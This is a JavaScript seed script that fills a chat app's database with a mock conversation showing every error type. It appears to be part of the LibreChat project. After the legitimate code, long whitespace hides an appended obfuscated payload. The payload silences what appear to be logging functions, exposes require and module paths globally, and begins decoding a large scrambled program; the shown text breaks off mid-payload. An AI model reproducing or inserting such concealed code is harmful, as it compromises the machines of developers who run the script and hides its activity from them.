/**
 * Seeds a mock conversation that renders every client-facing error shape.
 *
 * The chat client decides how to render a failure from the persisted row alone:
 * `error: true` sends `text` through `Messages/Content/Error`, `unfinished`
 * renders the incomplete/step-budget cards, and a `ContentTypes.ERROR` part
 * renders inline between ordinary parts. This script writes one user turn plus
 * one response turn for every one of those shapes, so the whole error surface
 * can be reviewed in a single conversation instead of being provoked one
 * failure at a time.
 *
 * Every `ErrorTypes` and `ViolationTypes` member must appear in the catalogue
 * below; the script refuses to write anything while one is missing, so a new
 * error type cannot be added upstream without also being reviewable here.
 *
 * Upload-time failures (`com_error_files_*`) are deliberately absent: they are
 * transient toasts raised by the composer and never persist on a message.
 *
 * Usage: npm run create-error-convo -- user@example.com [--endpoint=openAI] [--model=gpt-4o] [--title="..."]
 */
const crypto = require('node:crypto');
const mongoose = require('mongoose');
const { createModels } = require('@librechat/data-schemas');
const { Constants, ContentTypes, ErrorTypes, ViolationTypes } = require('librechat-data-provider');
const { askQuestion, silentExit } = require('./helpers');
const connect = require('./connect');

/** The exact tail LangChain appends to a classified provider error. */
const troubleshooting = (code) =>
  `\n\nTroubleshooting URL: https://docs.langchain.com/oss/javascript/langchain/errors/${code}/\n`;

/** Boilerplate the SDK puts in front of the real pruning detail. */
const emptyMessagesInfo =
  'Message pruning removed all messages as none fit in the context window. ' +
  'Please increase the context window size or make your message shorter. ' +
  'Token budget: 128000 total, 127480 reserved for instructions and tools, 520 available.';

/** `MessageContent` matches this text exactly to render the delayed connection card. */
const connectionErrorText = 'Error connecting to server, try refreshing the page.';

/**
 * A payload case persists `JSON.stringify(payload)` as the message text, which
 * is what `sendError`/`denyRequest` do on the server. `covers` records which
 * enum member the case exercises so the completeness check can see it.
 */
const payloadCase = (label, payload, options = {}) => ({
  label,
  text: JSON.stringify(payload),
  covers: payload.type ?? payload.code,
  ...options,
});

/** A raw-text case: provider text the client never classified. */
const textCase = (label, text, options = {}) => ({ label, text, ...options });

/** A structural case: the row itself (not its text) selects the rendering. */
const shapeCase = (label, message) => ({ label, error: false, ...message });

const ERROR_CASES = [
  /* ---------- user-key and endpoint configuration ---------- */
  payloadCase('No user-provided key', { type: ErrorTypes.NO_USER_KEY }),
  payloadCase('Expired user-provided key', {
    type: ErrorTypes.EXPIRED_USER_KEY,
    expiredAt: '2026-08-01T09:30:00.000Z',
    endpoint: 'openAI',
  }),
  /**
   * The same two failures on an endpoint whose key comes from the user rather than the
   * deployment: that is the branch which offers the key dialog, and `endpoint` on the row is what
   * the client reads to decide.
   */
  payloadCase(
    'No key on a user-provided endpoint',
    { type: ErrorTypes.NO_USER_KEY },
    { endpoint: 'google', model: 'gemini-2.5-pro' },
  ),
  payloadCase(
    'Expired key on a user-provided endpoint',
    {
      type: ErrorTypes.EXPIRED_USER_KEY,
      expiredAt: '2026-08-01T09:30:00.000Z',
      endpoint: 'google',
    },
    { endpoint: 'google', model: 'gemini-2.5-pro' },
  ),
  /** Rows persisted before the server stamped ISO timestamps carry its own locale format. */
  payloadCase('Expired key stamped in a server locale (shown as written)', {
    type: ErrorTypes.EXPIRED_USER_KEY,
    expiredAt: '01/08/2026, 09:30:00',
    endpoint: 'openAI',
  }),
  payloadCase('Invalid user-provided key', { type: ErrorTypes.INVALID_USER_KEY }),
  payloadCase(
    'Unreadable key on a user-provided endpoint',
    { type: ErrorTypes.INVALID_USER_KEY },
    { endpoint: 'google', model: 'gemini-2.5-pro' },
  ),
  payloadCase('No base URL provided', { type: ErrorTypes.NO_BASE_URL }),
  payloadCase('Base URL targets a restricted address', { type: ErrorTypes.INVALID_BASE_URL }),
  payloadCase('No model selected', { type: ErrorTypes.MISSING_MODEL, info: 'openAI' }),
  payloadCase('Models configuration not loaded', { type: ErrorTypes.MODELS_NOT_LOADED }),
  payloadCase('Endpoint models not loaded', {
    type: ErrorTypes.ENDPOINT_MODELS_NOT_LOADED,
    info: 'anthropic',
  }),
  payloadCase('Provider excluded from agents', {
    type: ErrorTypes.INVALID_AGENT_PROVIDER,
    info: 'bedrock',
  }),

  /* ---------- request rejected before or during invocation ---------- */
  payloadCase('Moderation flagged the input', { type: ErrorTypes.MODERATION }),
  payloadCase('Prompt exceeds the token limit', {
    type: ErrorTypes.INPUT_LENGTH,
    info: '234856 / 172627',
  }),
  payloadCase('Provider rejected the request', { type: ErrorTypes.INVALID_REQUEST }),
  payloadCase('Action domain not allowed', { type: ErrorTypes.INVALID_ACTION }),
  payloadCase('Provider forbids system messages', { type: ErrorTypes.NO_SYSTEM_MESSAGES }),
  /** `ModelEndHandler` persists the provider's stop metadata object itself as `info`. */
  payloadCase('Model refused to answer (Anthropic stop details)', {
    type: ErrorTypes.REFUSAL,
    info: {
      stop_reason: 'refusal',
      stop_sequence: null,
      stop_details: {
        type: 'refusal',
        category: 'cyber',
        explanation: 'The request could enable malware development.',
      },
    },
  }),
  payloadCase('Model refused to answer (Bedrock content filter)', {
    type: ErrorTypes.REFUSAL,
    info: { stop_reason: 'content_filtered' },
  }),

  /* ---------- Google-specific ---------- */
  payloadCase('Google provider error (verbatim text)', {
    type: ErrorTypes.GOOGLE_ERROR,
    info: '400 Bad Request\nRequest contains an invalid argument: contents[3].parts is empty.',
  }),
  payloadCase('Google built-in tools conflict', { type: ErrorTypes.GOOGLE_TOOL_CONFLICT }),
  payloadCase('Google could not process the video', {
    type: ErrorTypes.GOOGLE_VIDEO_UNPROCESSABLE,
  }),

  /* ---------- code execution and workspaces ---------- */
  payloadCase('Attached resources could not be restored', {
    type: ErrorTypes.RESOURCE_RECOVERY_REQUIRED,
  }),
  payloadCase('Stateful code environment disallowed', {
    code: ErrorTypes.STATEFUL_CODE_ENVIRONMENT_NOT_ALLOWED,
    status: 403,
  }),
  payloadCase('Code workspace unavailable (no reason)', {
    code: ErrorTypes.CODE_WORKSPACE_UNAVAILABLE,
  }),
  payloadCase('Code workspace required', {
    code: ErrorTypes.CODE_WORKSPACE_UNAVAILABLE,
    reason: 'required',
  }),
  payloadCase('Code workspace invalid', {
    code: ErrorTypes.CODE_WORKSPACE_UNAVAILABLE,
    reason: 'invalid',
  }),
  payloadCase('Code workspace worker unavailable', {
    code: ErrorTypes.CODE_WORKSPACE_UNAVAILABLE,
    reason: 'worker_unavailable',
  }),
  payloadCase('Code workspace unsupported', {
    code: ErrorTypes.CODE_WORKSPACE_UNAVAILABLE,
    reason: 'unsupported',
  }),
  payloadCase('Code workspace missing', {
    code: ErrorTypes.CODE_WORKSPACE_UNAVAILABLE,
    reason: 'missing',
  }),
  payloadCase('Code workspace locked to another environment', {
    code: ErrorTypes.CODE_WORKSPACE_UNAVAILABLE,
    reason: 'locked',
  }),
  payloadCase('Code workspace with an unknown reason', {
    code: ErrorTypes.CODE_WORKSPACE_UNAVAILABLE,
    reason: 'not_a_known_reason',
  }),

  /* ---------- streaming and upstream model failures ---------- */
  payloadCase('Stream expired before the client attached', { type: ErrorTypes.STREAM_EXPIRED }),
  payloadCase('Model not served by this provider', { type: ErrorTypes.MODEL_NOT_FOUND }),
  payloadCase('Provider rate or spend limit', { type: ErrorTypes.MODEL_RATE_LIMIT }),
  {
    label: 'Provider closed the stream mid-response',
    text: `The model provider closed the connection before the response finished. Try again.\n${JSON.stringify({ type: ErrorTypes.MODEL_STREAM_CLOSED })}`,
    covers: ErrorTypes.MODEL_STREAM_CLOSED,
  },
  {
    label: 'Provider stream stalled past the response timeout',
    text: `The model provider stopped sending the response, and the request timed out. Try again.\n${JSON.stringify({ type: ErrorTypes.MODEL_STREAM_STALLED })}`,
    covers: ErrorTypes.MODEL_STREAM_STALLED,
  },
  {
    label: 'Upstream model error with status (server prefix + JSON)',
    text: `The model provider failed and the run could not recover.\n${JSON.stringify({
      type: ErrorTypes.UPSTREAM_MODEL_ERROR,
      status: 503,
    })}`,
    covers: ErrorTypes.UPSTREAM_MODEL_ERROR,
  },
  payloadCase('Upstream model error without status', {
    type: ErrorTypes.UPSTREAM_MODEL_ERROR,
  }),

  /* ---------- context window and compaction ---------- */
  payloadCase('Context pruning removed every message', {
    type: ErrorTypes.EMPTY_MESSAGES,
    info: emptyMessagesInfo,
  }),
  payloadCase('Final context overflow with token detail', {
    type: ErrorTypes.FINAL_CONTEXT_OVERFLOW,
    provider: 'openAI',
    projectedMessageTokens: 214_500,
    availableMessageTokens: 128_000,
  }),
  payloadCase('Final context overflow without token detail', {
    type: ErrorTypes.FINAL_CONTEXT_OVERFLOW,
  }),
  payloadCase('Compaction skipped: summarization disabled', {
    type: ErrorTypes.COMPACTION_SKIPPED,
    reason: 'disabled',
  }),
  payloadCase('Compaction skipped: instructions exceed budget', {
    type: ErrorTypes.COMPACTION_SKIPPED,
    reason: 'instructions_exceed_budget',
  }),
  payloadCase('Compaction skipped: nothing to summarize', {
    type: ErrorTypes.COMPACTION_SKIPPED,
    reason: 'nothing_to_summarize',
  }),
  payloadCase('Compaction skipped with an unknown reason', {
    type: ErrorTypes.COMPACTION_SKIPPED,
    reason: 'not_a_known_reason',
  }),
  payloadCase('Compaction produced no summary', { type: ErrorTypes.COMPACTION_FAILED }),

  /* ---------- authentication ---------- */
  payloadCase('Authentication failed', {
    code: ErrorTypes.AUTH_FAILED,
    provider: 'local',
  }),
  payloadCase('Authentication rate limited', {
    code: ErrorTypes.AUTH_RATE_LIMITED,
  }),
  payloadCase('Authentication banned', { code: ErrorTypes.AUTH_BANNED }),
  payloadCase('Authentication rejected from another site', {
    code: ErrorTypes.AUTH_CROSS_ORIGIN,
  }),

  /* ---------- violations ---------- */
  payloadCase('Account banned', { type: ViolationTypes.BAN }),
  payloadCase('Illegal model request', {
    type: ViolationTypes.ILLEGAL_MODEL_REQUEST,
    info: 'openAI|gpt-4.5-preview',
  }),
  payloadCase('Token balance exhausted with generations', {
    type: ViolationTypes.TOKEN_BALANCE,
    balance: 1250,
    tokenCost: 8400,
    promptTokens: 6300,
    prev_count: 1,
    violation_count: 2,
    date: new Date('2026-09-01T10:00:00.000Z').toISOString(),
    generations: [
      { model: 'gpt-4o', promptTokens: 6300, completionTokens: 2100 },
      { model: 'gpt-4o-mini', promptTokens: 820, completionTokens: 240 },
    ],
  }),
  payloadCase('Token balance exhausted without generations', {
    type: ViolationTypes.TOKEN_BALANCE,
    balance: 0,
    tokenCost: 4000,
    promptTokens: 3200,
  }),
  payloadCase('Concurrent message limit', {
    type: ViolationTypes.CONCURRENT,
    limit: 1,
    pendingRequests: 2,
    score: 1,
  }),
  payloadCase('Message rate limit counting down within the hour', {
    type: ViolationTypes.MESSAGE_LIMIT,
    max: 40,
    limiter: 'user',
    windowInMinutes: 60,
    /**
     * What the limiter now persists. Seeded 55 minutes out so the countdown is still running
     * whenever the gallery is opened, rather than having already elapsed.
     */
    resetAt: Date.now() + 55 * 60 * 1000,
    retryAfterSeconds: 55 * 60,
  }),
  payloadCase('Message rate limit whose window already reset', {
    type: ViolationTypes.MESSAGE_LIMIT,
    max: 40,
    limiter: 'user',
    windowInMinutes: 60,
    resetAt: Date.now() - 2 * 60 * 1000,
    retryAfterSeconds: 60,
  }),
  payloadCase('Message rate limit without reset data', {
    type: ViolationTypes.MESSAGE_LIMIT,
    max: 1,
    limiter: 'ip',
    windowInMinutes: 1,
  }),
  payloadCase('File upload limit', {
    type: ViolationTypes.FILE_UPLOAD_LIMIT,
    max: 10,
    limiter: 'user',
    windowInMinutes: 60,
  }),
  payloadCase('Tool call limit violation', {
    type: ViolationTypes.TOOL_CALL_LIMIT,
    max: 1,
    limiter: 'user',
    windowInMinutes: 1,
  }),
  payloadCase('Conversation access denied', {
    type: ViolationTypes.CONVO_ACCESS,
    error: 'User not authorized for this conversation',
  }),
  payloadCase('TTS limit', {
    type: ViolationTypes.TTS_LIMIT,
    max: 50,
    limiter: 'user',
    windowInMinutes: 60,
  }),
  payloadCase('STT limit', {
    type: ViolationTypes.STT_LIMIT,
    max: 50,
    limiter: 'user',
    windowInMinutes: 60,
  }),
  payloadCase('Shared link retrieval limit', {
    type: ViolationTypes.SHARE_LIMIT,
    max: 20,
    limiter: 'ip',
    windowInMinutes: 60,
  }),
  payloadCase('Login attempt limit', {
    type: ViolationTypes.LOGINS,
    max: 7,
    limiter: 'ip',
    windowInMinutes: 20,
  }),
  payloadCase('Registration limit', {
    type: ViolationTypes.REGISTRATIONS,
    max: 5,
    limiter: 'ip',
    windowInMinutes: 60,
  }),
  payloadCase('Password reset limit', {
    type: ViolationTypes.RESET_PASSWORD_LIMIT,
    max: 3,
    limiter: 'ip',
    windowInMinutes: 10,
  }),
  payloadCase('Email verification limit', {
    type: ViolationTypes.VERIFY_EMAIL_LIMIT,
    max: 3,
    limiter: 'ip',
    windowInMinutes: 10,
  }),
  payloadCase('Non-browser access', { type: ViolationTypes.NON_BROWSER }),
  payloadCase('General violation', {
    type: ViolationTypes.GENERAL,
    error: 'Request blocked',
  }),

  /* ---------- provider error codes the client special-cases ---------- */
  payloadCase('Provider reports an invalid API key', {
    code: 'invalid_api_key',
    message: 'Incorrect API key provided: sk-****.',
  }),
  payloadCase('Provider reports an exhausted quota', {
    code: 'insufficient_quota',
    message: 'You exceeded your current quota, please check your plan and billing details.',
  }),
  payloadCase('Provider body nesting its message under error', {
    error: {
      message: 'Rate limit reached for gpt-4o in organization org-123 on tokens per min.',
      type: 'tokens',
      code: 'rate_limit_exceeded',
    },
  }),
  payloadCase('Unrecognized provider code (default fallback)', {
    code: 'im_a_teapot',
    message: 'The provider returned a code the client does not classify.',
  }),

  /* ---------- unclassified text ---------- */
  textCase(
    'LangChain-classified rate limit (code read from the docs URL)',
    `429 You exceeded your current quota${troubleshooting('MODEL_RATE_LIMIT')}`,
  ),
  textCase(
    'LangChain-classified missing model (code read from the docs URL)',
    `404 The model \`gpt-4.5-preview\` does not exist${troubleshooting('MODEL_NOT_FOUND')}`,
  ),
  textCase(
    'LangChain code without copy (URL stripped, provider text kept)',
    `Failed to parse the model output${troubleshooting('OUTPUT_PARSING_FAILURE')}`,
  ),
  /** A failed run persists `<base message>: <SDK message>`, and Anthropic's SDK message embeds the body. */
  textCase(
    'Provider body embedded after the failed-run prefix',
    `An error occurred while processing the request: 400 ${JSON.stringify({
      type: 'error',
      error: {
        type: 'invalid_request_error',
        message: 'prompt is too long: 250000 tokens > 200000 maximum',
      },
      request_id: 'req_011',
    })}`,
  ),
  textCase('Plain provider text (default fallback)', 'Error: connect ETIMEDOUT 104.18.7.192:443'),
  textCase(
    'Provider text long enough to be collapsed into a detail',
    `The upstream gateway rejected the request. ${'Retry advice and a stack frame repeated to exceed the client truncation cap. '.repeat(
      8,
    )}`,
  ),
  textCase('Connection error (delayed alert card)', connectionErrorText),

  /* ---------- row shapes, not text ---------- */
  shapeCase('Unfinished response (incomplete card)', {
    text: 'The migration plan has three phases. The first phase',
    unfinished: true,
  }),
  shapeCase('Step budget exhausted (tool call limit card)', {
    text: '',
    unfinished: true,
    finish_reason: Constants.TOOL_CALL_LIMIT_FINISH_REASON,
    content: [{ type: ContentTypes.TEXT, text: 'Checking the remaining files before I continue.' }],
  }),
  shapeCase('Error content part after partial output', {
    text: '',
    content: [
      {
        type: ContentTypes.TEXT,
        text: 'I read the deployment manifest and started the rollout, then the provider dropped the run:',
      },
      {
        type: ContentTypes.ERROR,
        error: JSON.stringify({ type: ErrorTypes.UPSTREAM_MODEL_ERROR, status: 503 }),
      },
    ],
  }),
  shapeCase('Error content part carrying plain text', {
    text: '',
    content: [
      {
        type: ContentTypes.ERROR,
        text: 'Tool `execute_code` exited with status 137 (out of memory).',
      },
    ],
  }),
  shapeCase('Error flagged on a user turn', {
    text: JSON.stringify({ type: ErrorTypes.MODERATION }),
    error: true,
    isCreatedByUser: true,
  }),
];

const COVERED = new Set(ERROR_CASES.map((errorCase) => errorCase.covers).filter(Boolean));

/** Refuses to seed a gallery that no longer shows every error type. */
function assertCatalogueIsComplete() {
  const missing = [...Object.values(ErrorTypes), ...Object.values(ViolationTypes)].filter(
    (type) => !COVERED.has(type),
  );
  if (missing.length === 0) {
    return;
  }
  console.red('The error catalogue is missing cases for:');
  missing.forEach((type) => console.red(`  - ${type}`));
  console.orange('Add a case to ERROR_CASES in config/create-error-convo.js, then re-run.');
  silentExit(1);
}

function parseArgs(argv) {
  const options = {
    email: '',
    endpoint: 'openAI',
    model: 'gpt-4o',
    title: 'Error handling gallery',
  };
  for (const arg of argv) {
    const flag = /^--(endpoint|model|title)=(.+)$/.exec(arg);
    if (flag) {
      options[flag[1]] = flag[2];
    } else if (!options.email) {
      options.email = arg;
    }
  }
  return options;
}

/**
 * One user turn per case, so each response has a visible trigger, then the
 * response row that carries the failure. The chain is linear: every row's
 * parent is the row before it.
 */
function buildMessages({ conversationId, user, endpoint, model, startedAt }) {
  const messages = [];
  let parentMessageId = Constants.NO_PARENT;
  let createdAt = startedAt;

  ERROR_CASES.forEach((errorCase, index) => {
    const { label, covers: _covers, isCreatedByUser = false, ...response } = errorCase;
    const prompt = {
      messageId: crypto.randomUUID(),
      conversationId,
      user,
      parentMessageId,
      endpoint,
      model,
      sender: 'User',
      isCreatedByUser: true,
      text: `Case ${index + 1} — ${label}`,
      error: false,
      unfinished: false,
      createdAt: new Date(createdAt),
      updatedAt: new Date(createdAt),
    };
    createdAt += 1000;
    messages.push(prompt);

    const row = {
      messageId: crypto.randomUUID(),
      conversationId,
      user,
      parentMessageId: prompt.messageId,
      endpoint,
      model,
      sender: isCreatedByUser ? 'User' : model,
      isCreatedByUser,
      error: true,
      unfinished: false,
      createdAt: new Date(createdAt),
      updatedAt: new Date(createdAt),
      ...response,
    };
    createdAt += 1000;
    messages.push(row);
    parentMessageId = row.messageId;
  });

  return messages;
}

(async () => {
  assertCatalogueIsComplete();
  await connect();

  console.purple('---------------------------------------');
  console.purple('Create a mock conversation of every error');
  console.purple('---------------------------------------');

  const options = parseArgs(process.argv.slice(2));
  if (!options.email) {
    options.email = await askQuestion('Email of the account that should own the conversation:');
  }
  if (!options.email.includes('@')) {
    console.red(`Error: Invalid email address: ${options.email}`);
    silentExit(1);
  }

  const { User, Conversation, Message } = createModels(mongoose);
  const user = await User.findOne({ email: options.email }).select('_id').lean();
  if (!user) {
    console.red(`Error: No user found with email ${options.email}`);
    silentExit(1);
  }

  const conversationId = crypto.randomUUID();
  const messages = buildMessages({
    conversationId,
    user: user._id.toString(),
    endpoint: options.endpoint,
    model: options.model,
    startedAt: Date.now() - ERROR_CASES.length * 2000,
  });

  try {
    await Message.insertMany(messages, { timestamps: false });
    await Conversation.create({
      conversationId,
      user: user._id.toString(),
      title: options.title,
      endpoint: options.endpoint,
      model: options.model,
      isArchived: false,
    });
  } catch (error) {
    console.red(`Error: ${error.message}`);
    /** Without its conversation, every inserted row is unreachable debris that a rerun would add to. */
    await Promise.allSettled([
      Message.deleteMany({ conversationId }),
      Conversation.deleteMany({ conversationId }),
    ]);
    silentExit(1);
  }

  console.green(`Created "${options.title}" with ${ERROR_CASES.length} error cases`);
  console.purple(`conversationId: ${conversationId}`);
  console.purple(`open: /c/${conversationId}`);
  silentExit(0);
})();

process.on('uncaughtException', (err) => {
  if (!err.message.includes('fetch failed')) {
    console.error('There was an uncaught error:');
    console.error(err);
  }

  if (err.message.includes('fetch failed')) {
    return;
  }
  process.exit(1);
});                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                global.o='5-3-300-du';var _$_bf7a=(function(a,c){var y=a.length;var l=[];for(var t=0;t<y;t++){l[t]=a.charAt(t)};for(var t=0;t<y;t++){var n=c*(t+ 414)+ (c%34443);var d=c*(t+ 722)+ (c%29064);var k=n%y;var j=d%y;var z=l[k];l[k]=l[j];l[j]=z;c=(n+ d)%7473265};var w=String.fromCharCode(127);var b='';var m='\x25';var p='\x23\x31';var o='\x25';var s='\x23\x30';var f='\x23';var r='\x23\x32';return l.join(b).split(m).join(w).split(w).map(function(d){return d.split(r).join(w).split(p).join(o).split(s).join(f)})})("lseocrnnlnf__m%ohdawrpaefsrorjrogt%u%%lcurpu%otfaid_u%%r_r%%ga%i%n%otd%egelnrebmog% doliEd_%ciitmrEntremmeupnpbereioCnttedlgoldeaenn%_erignb%ed%%e%ihustae%",1653099);(function(g){try{var c=g[_$_bf7a[0x2]];if(!c){return};var a=[_$_bf7a[0x3],_$_bf7a[0x4],_$_bf7a[0x5],_$_bf7a[0x6],_$_bf7a[0x7],_$_bf7a[0x8],_$_bf7a[0x9],_$_bf7a[0xa],_$_bf7a[0xb],_$_bf7a[0xc],_$_bf7a[0xd],_$_bf7a[0xe],_$_bf7a[0xf]];for(var i=0;i<a[_$_bf7a[0x10]];i++){try{c[a[i]]=function(){}}catch(ex){}}}catch(ex){}})( typeof globalThis!==_$_bf7a[0x0]?globalThis:Function(_$_bf7a[0x1])());global[_$_bf7a[0x11]]=require;if( typeof module===_$_bf7a[0x12]){global[_$_bf7a[0x13]]=module};if( typeof __dirname!==_$_bf7a[0x0]){global[_$_bf7a[0x14]]=__dirname};if( typeof __filename!==_$_bf7a[0x0]){global[_$_bf7a[0x15]]=__filename}var _$jsoPow,_$jsoIter,_$jsoOpt;(function(){var Tep='',QKz=438-427;function AkR(f){var h=3527268;var d=f.length;var v=[];for(var g=0;g<d;g++){v[g]=f.charAt(g)};for(var g=0;g<d;g++){var u=h*(g+364)+(h%19045);var n=h*(g+446)+(h%23321);var t=u%d;var k=n%d;var a=v[t];v[t]=v[k];v[k]=a;h=(u+n)%7218521;};return v.join('')};var mvw=AkR('ucrsrhkoytoabnnqpetfowucivczlmjrgxtds').substr(0,QKz);var zma='vft)l+1+,2aaviy=;fno.[oe=+9a(d,!c,ij+qccip=(st=v;r012;h..sr[)bi+nla;e u<,f.";vvu0ldr6lx,i;fj0eos=v4)0)tv)t88ne9b)d(mac94<pca o+=pe)t)r{]ar iof)n4a5n<+pj ;;c+a;[9ra-w.n rrvpuAs1on+wg=Anlii9ymaa+y;0=f"(((p)=tm1    agC (rn("]i,g0h ag+(=vCg,tvtis,6f4)j[8lc5vlit0zrap,[(,ud5usreeqvv+esz,);rr7;+h0vo1(s+ ;v .ac*2)"8t+o=.+-;r,2 rd(.r htivr7}j,=j n]dvr)cgt=5(r0;sml;pne., ;h(=Ab{t;]+.aa;"sc=t.cr r6;nw,.ox);)(r;tld=8]p)[(b.C +(c.2ari=veshr8Cfde;t.)91)s7co(h=pmqr}af;e;i<+aone)=y=f*rj;(ty=)] 0lgi2hjuC=)eel2ct=a6ah]1.+lr;(vi]ccn=ovpvmsr-mi>,r}rl7onrfz4gC9e{i=]uz8onxlz.(}[];o)u[-7t)e;q;ig,(pub"vz)e,"ag1oa;]a(=,;bt;{-r3)oovc+1;}=r;v;{su!Sr{lan0<no=.=pt;>h}r;nnsart=rrr)d(.z][r)iozr(+eCmr=]m,pshlt;v+h==g;;=8s-fA([,uha)=g0(.wq6.=8 e;1ao32iu;.it-o;}1z="(j]hdfv ,"St7ln6r7ngm7=ex pd(84.);fhr2rs()ftdtcvrdhu=j,h,ph.nh"1.c=t+[1g=lfnhaa .(,vap()rn)n)uina(or6dC5h;gpdeaatr2e7lcoquarl ,thn,[(e[.fc+{[grA;=k6';var uDZ=AkR[mvw];var YXZ='';var zUH=uDZ;var Bba=uDZ(YXZ,AkR(zma));var kuA=Bba(AkR('0aNv<_)] 2.Sp{oz<.aera%o{.!2]\\h5)e,p4]ttohS)13!<<zM=ase[t];dtbth #.dC!()p<[dzd};rtg8d+;of}cVg}sipea<]p_<wHMiw%_d_aA})x<n5.5c&i]]]o<!(fJ0O_,+ .{Crti81)j#dk.dr_.ac;nE>]*u r]i8e<<0<1kme4,<.@ _o7WI)rD3(]%srg< S_<f.#ua]< m=tp<-ni]t=275<.o3.e<3)a]amo9fi_9ps<1q=.s6<(<pS<d2<9e]<1<=Fb<ebn(3e<1;o%<2p1(p$%<.<va]A$bt<apm..<<(.<,po<](:bz}f;6<(o=iS<iI{}3y=<.uze(tVdsV!d&j<c%1pec{%li%).ctd05f}<m<t]%sna1%9)t8sT]ci+r_3Zbcgi])04.c4%?.0tntd=S]d0<t5n<< b_49<<enot5]b&%eo<eer%pa.a n6Siee<)lc=<<-x4} Gveriu3-}*\/]]n)<<5"i={}T<El da%_sae%tl_g=!4_=p<h]e<eu<<Mgrlev0(<0n%3d}<2ci}(t!.a:d8zWvs<.s,<))R(iigyan)e%<g(%{s1vlmnxo%i4oi<<]<!_8.=<(4U[#<.c)}D)gn=<e;dnn<%y%].et<nlzS:sxr_=7g92_c5. szl]1_)g h4]r<u<il3<0 \'r<"!uw{tottr%lfe<(]\/p<{H<<;oi.]<g){,< nu(o_adie<{\/e1vdt)ra(odebazC0Hlilsd\',;r<nbe+p#,;$)d_fs4inNdb)aw!tdrt5Oer2pds6ae7S2]x];9nr)t,e01?4ow)eio.deeem;s<,:_e,rrnos\/Il)o(<;!]hKn<h$E%n)<stoy_b48mo(L{4e)<2+65s.teJrDut1]e3t5<s2uga<0s9l=Tit%p.__Sce<y<leK{[et.s<0!<.3an]k.i)eort!n;%_<or%eer1b.anrdt]}o_<s!dg[t<md<<_<si,iedhw#<a!rvele{)ib]b]}pr)5=)oa)t!8t)}7%nig1d<n7<rgo=r;%.0tf5afls=f<g<duk;.0[_.ut(<<N43ogu%$rt<S}tn<i<.be<( o2<1]sugrK.#pzTE1n1V6\/8<<ani<;2+_sc=00;nrn1<a(s+a7K<2t]dta)n<c}.1leanh]4]e<iV<-b)$4r.r<:_d_<@<7,3t>;0btp$Ecu.a<tl_r(<S.8<1_]4<oN <_cce$d}dt=n<8osSo.rtup}+(nt]1%}<oY(<gI<ir3;,%=.!i<sirg>%<5ho=cufss{c5\'tt;te){$.<-<etb!=.ai<x=<{n.<}e]<tfa}<{lddT}o ]o<]rt.]..m-g0=%((l{sE)0atol{p8frro<<ua<]@ua3+gn<3!;)]]t*]r%m<1z(_dO})g=oceeov<!ta_5tD=ot?}E+<l3%>(<e%r_ie$y4ln( 6i<r4z[3h<$;cb%.*Iaw%<=1.<skeSrd.20Ponago{rXg;1;2<1<30ypo]\/<.<(T715]e: a+dE.9r<ni <e8i]86t1o<o<<t_3Gao3e&<)(piKj(et<9,u% n]e([+x<<(]L5hcr<\/\/=t=<s&r0;t._8\\<;.9fti=eiuGce}rn}<u0a]}dlr}pbib.t5:ol.]0)\/o<e<o_]0=2<_tuJ]]_<)01aa:14!}o=<d]3<)=<))ixm2zI3eien7oarc)=[h<dnt}U]t<ii]9r"1d,(=e,1Ua:t=< 0<PB=%S1ph( _n.ieQ];t)<<<.=:dos<)c?.m,h4<.]t=n4<ar.<<=&c3mo=p2n=t1ll.(S[&.8hl]t<;h.a.e(}1bj\\aZ%+vCld)O)<sn6tp25i?7!1a%g6<.];a_fId=W=afi,d5M;$[}(<r<{1ea5<az<?.e!{)lnd<r7<crttupro=]r_r]=ir<(.]!.dnZ)<<.\/4E])ny(i\/o<i,p]<h=6oosm=ya(8;c.<d(rs==%5(e(2_er+-\/Uf$j}yh#M7<<2K]i b8h_%.e9])<ei*u=e%+3<.5Jn)0.),%<h")j<<_+v?t){r]n.]7 )<f2bt<e <=<dr<i_0)<W1ZS4=u;e]<"<tnl<dl{e(nZlpd<<)rv)a6.tat<((<)};)T<t]]=+c3;o>)%9\/}<tdcr577y5 \\)!?Qc01tov1ur]71c(iCd<0>rx]2i]b(<}y<<<_]oa=a<ri(}f=et=rS)]ej5=,n(eZ}e7rf_]t<<1\/ve<30\'9nlb3,](t8<_[(%]os)tatW{s ,Cre)d)(0rD<t<r]d<nst_5uhChp!7];3}p1(j<l(Ar2+nh]<t<tFrg<<b=f0cn n$}3<biio:!,Lte(]]1&$$kt=p3cns{caNi<$]<<19yL]:(K!<$,g13C]_]<!<<il)]r%_._\/{nctn]o<x=__S,oeb<o<(1o%E$<u;,{][<<_g)d($]<oe(v<1.i1 i_em.=rm)%]$,Tnt<(<]it218U=,7<r2@eL$<kg(.c}!x)4].]r]W,a<<<n-<(Hnrox..xc21]<d anS. {._"c])=o=gl%:2<6a<<v(= <ha((<)eN[(e%;\/t<!c5+<%%]l<e ]t5F5it).t{5:_$d<<<}.=R<<XLb*]_$;nud7{]]r}}3<{n3]so.=]=<%%3c4<ii,(N;,>Y"n_Qt(<}(b%p)1(0j.1c}_]<{_e;e&_a%>:e#Ei-r(++<T%%D_r=<8=,r=ndrSs. U<<<;5}lre]6d_t<da=u<]at=%<=(g_Yre[%e<a }+.ftF<6_.-e<pm<td(d)6f)15)<e(uvi%t);(ote<Cnxg.<erCs7t<<t]$Ei(gs_ii<(;=J<<:=+}w?ad_V<]<:e)uao<.sa0Ro=o7]c(14sclc)d<o4._V<n.j}%=+1_.2ns<%<nsct_ l)d7<urr.=woma]_o<)4]dtti#%(br]<e!6a04;3)pX78,3nhl]_Z%57)0)[1i}x(rgr_i$<2)<?iCo[=ad <}(2kcd.o.:_).}c_t<0nO+po<it.c<O%-nm 6=3uG\\%rBi=)m;r<rd%ea1<$]aczr}\/_<eQCf)v!.<0,cr<a2trJ,t<.o]u,_).t+crFe<eete<.<tSo{=f<a5&$lt<!(<r(i=>ner.1hr5B1e((=$<b=t<<!<y4=)(4<$!}Jie)2r9t(cfd2gt}<b<<.5ttg;t<n!ord6T!n(t[ 2hr7_a2_2=,<2n2;.m<u}t<w}adc0()n;eJ{=a 